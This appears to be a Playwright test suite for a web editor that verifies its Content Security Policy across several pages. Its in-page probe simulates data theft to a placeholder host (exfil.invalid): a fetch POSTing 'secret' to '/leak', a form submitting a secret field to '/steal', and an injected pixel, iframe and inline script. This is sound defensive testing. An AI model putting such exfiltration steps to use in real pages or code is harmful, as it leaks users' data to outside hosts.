import { expect, test } from '@playwright/test';
import { encodeSharePayload } from '../src/editor/share-link';
import { serveAccount, setUp } from './account-helpers';
import { fillHostEditor, openSettings } from './settings-helpers';

const BLOCKED_ORIGIN = 'https://exfil.invalid';

async function sampleDocHash(): Promise<string> {
  const encoded = await encodeSharePayload({
    title: 'CSP check',
    text: '```calc\ninput x = 3 in 1..10\ny = x * 2\n```\n\nFormula: $x^2 = y + 3$\n\n:edit[Amount]{input=x} Result: :value[y]',
    format: 'markdown',
    view: 'rendered',
    edit: false,
  });
  if (!encoded.ok) throw new Error(encoded.reason);
  return `#doc=${encoded.payload}`;
}

for (const path of ['/read.html', '/embed.html', '/s/', '/', '/editor.html', '/migrate.html']) {
  test(`${path} ships a CSP that blocks injected forms, external fetches, images, frames, and inline scripts (#677, #767)`, async ({ page }) => {
    const externalRequests: string[] = [];
    await page.route(`${BLOCKED_ORIGIN}/**`, async route => {
      externalRequests.push(route.request().url());
      await route.abort();
    });

    const pageViolations: string[] = [];
    await page.addInitScript(() => {
      const store: string[] = [];
      (window as unknown as { __cspViolations: string[] }).__cspViolations = store;
      document.addEventListener('securitypolicyviolation', event => {
        store.push(event.effectiveDirective || event.violatedDirective);
      });
    });

    const reading = path === '/read.html' || path === '/embed.html';
    await page.goto(reading ? `${path}${await sampleDocHash()}` : path);

    if (reading) {
      await expect(page.locator('output')).toHaveText('6');
      pageViolations.push(...(await page.evaluate(() => (window as unknown as { __cspViolations: string[] }).__cspViolations)));
      expect(pageViolations).toEqual([]);
    }

    const meta = page.locator('meta[http-equiv="Content-Security-Policy"]');
    await expect(meta).toHaveCount(1);
    const policy = await meta.getAttribute('content');
    expect(policy).toContain("form-action 'none'");
    expect(policy).toContain("base-uri 'none'");
    expect(policy).toContain("object-src 'none'");
    // Only the multi-window page has iframes, and only of this site.
    expect(policy).toContain(path === '/' ? "frame-src 'self'" : "frame-src 'none'");

    // Execute in an ordinary page script: DevTools evaluation can bypass unsafe-eval CSP.
    const evalProbe = new URL('/__csp-eval-probe.js', page.url()).href;
    await page.route(evalProbe, route => route.fulfill({
      contentType: 'text/javascript',
      body: "try { (0, eval)('1 + 1'); window.__cspEvalBlocked = false; } catch { window.__cspEvalBlocked = true; }",
    }));
    await page.addScriptTag({ url: evalProbe });
    const evalBlocked = await page.evaluate(() => (window as unknown as { __cspEvalBlocked: boolean }).__cspEvalBlocked);

    const result = await page.evaluate(async origin => {
      const violations: string[] = [];
      const waitForViolation = (matches: (directive: string) => boolean, timeoutMs = 1000) =>
        new Promise<boolean>(resolve => {
          if (violations.some(matches)) return resolve(true);
          const timer = setTimeout(() => {
            document.removeEventListener('securitypolicyviolation', onViolation);
            resolve(false);
          }, timeoutMs);
          function onViolation(event: SecurityPolicyViolationEvent): void {
            const directive = event.effectiveDirective || event.violatedDirective;
            if (matches(directive)) {
              clearTimeout(timer);
              document.removeEventListener('securitypolicyviolation', onViolation);
              resolve(true);
            }
          }
          document.addEventListener('securitypolicyviolation', onViolation);
        });
      document.addEventListener('securitypolicyviolation', event => {
        violations.push(event.effectiveDirective || event.violatedDirective);
      });

      const fetchViolation = waitForViolation(d => d.startsWith('connect-src'));
      let fetchBlocked = false;
      try {
        await fetch(`${origin}/leak`, { method: 'POST', body: 'secret' });
      } catch {
        fetchBlocked = true;
      }

      const imgViolation = waitForViolation(d => d.startsWith('img-src'));
      const img = document.createElement('img');
      img.src = `${origin}/pixel.png`;
      document.body.appendChild(img);

      const scriptViolation = waitForViolation(d => d.startsWith('script-src'));
      const script = document.createElement('script');
      script.textContent = 'window.__cspInlineRan = true;';
      document.body.appendChild(script);
      const inlineRan = Boolean((window as unknown as { __cspInlineRan?: boolean }).__cspInlineRan);

      const frameViolation = waitForViolation(d => d.startsWith('frame-src'));
      const frame = document.createElement('iframe');
      frame.src = `${origin}/frame.html`;
      document.body.appendChild(frame);

      const formViolation = waitForViolation(d => d.startsWith('form-action'));
      const form = document.createElement('form');
      form.action = `${origin}/steal`;
      form.method = 'POST';
      const input = document.createElement('input');
      input.name = 'secret';
      input.value = 'value';
      form.appendChild(input);
      document.body.appendChild(form);
      form.requestSubmit();

      const sawFetch = await fetchViolation;
      const sawImg = await imgViolation;
      const sawScript = await scriptViolation;
      const sawFrame = await frameViolation;
      const sawForm = await formViolation;

      return { sawFetch, sawImg, sawScript, sawFrame, sawForm, fetchBlocked, inlineRan, stillOnPage: location.href };
    }, BLOCKED_ORIGIN);

    expect(result.fetchBlocked).toBe(true);
    expect(result.sawFetch).toBe(true);
    expect(result.sawImg).toBe(true);
    expect(result.inlineRan).toBe(false);
    expect(result.sawScript).toBe(true);
    expect(evalBlocked).toBe(true);
    expect(result.sawFrame).toBe(true);
    expect(result.sawForm).toBe(true);
    expect(result.stillOnPage).toContain(path);
    expect(externalRequests).toEqual([]);
  });
}

test('a first visit, Preview, Share, export and the account sign-in stay within the policy (#767)', async ({ page, context }) => {
  // The welcome needs a new browser; the owner key offers the drawn link-preview card in Share.
  await page.addInitScript(() => {
    if (window.top === window && !sessionStorage.getItem('csp-setup')) {
      sessionStorage.setItem('csp-setup', '1');
      localStorage.clear();
      localStorage.setItem('typebridge.shortLinkOwnerKey.v1', 'any key');
    }
  });
  const violations: string[] = [];
  await page.exposeFunction('__reportCsp', (violation: string) => { violations.push(violation); });
  await page.addInitScript(() => {
    document.addEventListener('securitypolicyviolation', event => {
      const report = (window as unknown as { __reportCsp: (violation: string) => void }).__reportCsp;
      report(`${location.pathname}: ${event.effectiveDirective} ${event.blockedURI}`);
    });
  });
  await serveAccount(context);
  await page.goto('/');
  await expect(page.frameLocator('#welcome-dialog iframe').locator('#embed-content .active-doc')).toBeVisible();
  await page.locator('#welcome-blank').click();

  const main = page.frameLocator('.host-window[data-window-id="main"] iframe');
  await expect(main.locator('#editor')).toBeEnabled();
  await fillHostEditor(main, '# Loan\n\n$x^2 = {{cost}}$\n\n```calc\ninput rate = 5 in 1..10\ncost = rate * 100\n```\n\n:slider[Rate]{input=rate} :value[cost]\n');
  await main.locator('#doc-menu-open').click();
  await main.locator('#document-format').selectOption('markdown');
  await main.locator('#doc-menu-open').click();
  await main.locator('#document-view-preview').click();
  await expect(main.locator('#rendered-document output[data-active-value="cost"]')).toHaveText('500');

  const hostUrl = page.url();
  const source = await main.locator('#editor').inputValue();
  const download = page.waitForEvent('download');
  for (const id of ['#doc-menu-open', '#export-open', '#export-html']) await main.locator(id).click();
  await main.getByRole('dialog', { name: 'Export interactive HTML' }).getByRole('button', { name: 'Export' }).click();
  expect((await download).suggestedFilename()).toContain('.html');
  // A download must not navigate the host/editor or open a spare tab to escape the policy.
  expect(page.url()).toBe(hostUrl);
  await expect(main.locator('#editor')).toHaveValue(source);
  expect(context.pages()).toEqual([page]);

  await main.locator('#share-open').click();
  const share = main.getByRole('dialog', { name: 'Share link', exact: true });
  await expect(share.getByRole('button', { name: 'Copy link' })).toBeEnabled();
  // Compact links prove that WebAssembly runs: without it Share falls back to a longer format.
  await expect(share.locator('#share-url')).toHaveValue(/#doc=3\./);
  await share.locator('#share-short-toggle').click();
  await share.locator('#share-short-preview').check();
  await expect.poll(() => share.locator('#share-short-preview-card').evaluate((image: HTMLImageElement) => image.naturalWidth)).toBe(1200);
  const link = await share.locator('#share-url').inputValue();
  await page.keyboard.press('Escape');

  // The reading page's Share shows the same card within its own policy.
  const reader = await context.newPage();
  await reader.addInitScript(() => localStorage.setItem('typebridge.shortLinkOwnerKey.v1', 'any key'));
  await reader.goto(`/read.html${new URL(link).hash}`);
  await reader.getByRole('button', { name: 'Share' }).click();
  await reader.locator('#share-short-toggle').click();
  await reader.locator('#share-short-preview').check();
  await expect.poll(() => reader.locator('#share-short-preview-card').evaluate((image: HTMLImageElement) => image.naturalWidth)).toBe(1200);
  await reader.close();

  await openSettings(page);
  await page.locator('#settings-account').getByRole('button', { name: 'Sign in' }).click();
  await expect(page.locator('#account-summary')).toHaveText('Signed in. Set up encryption before saving documents to your account.');
  await setUp(page);
  expect(violations).toEqual([]);
});
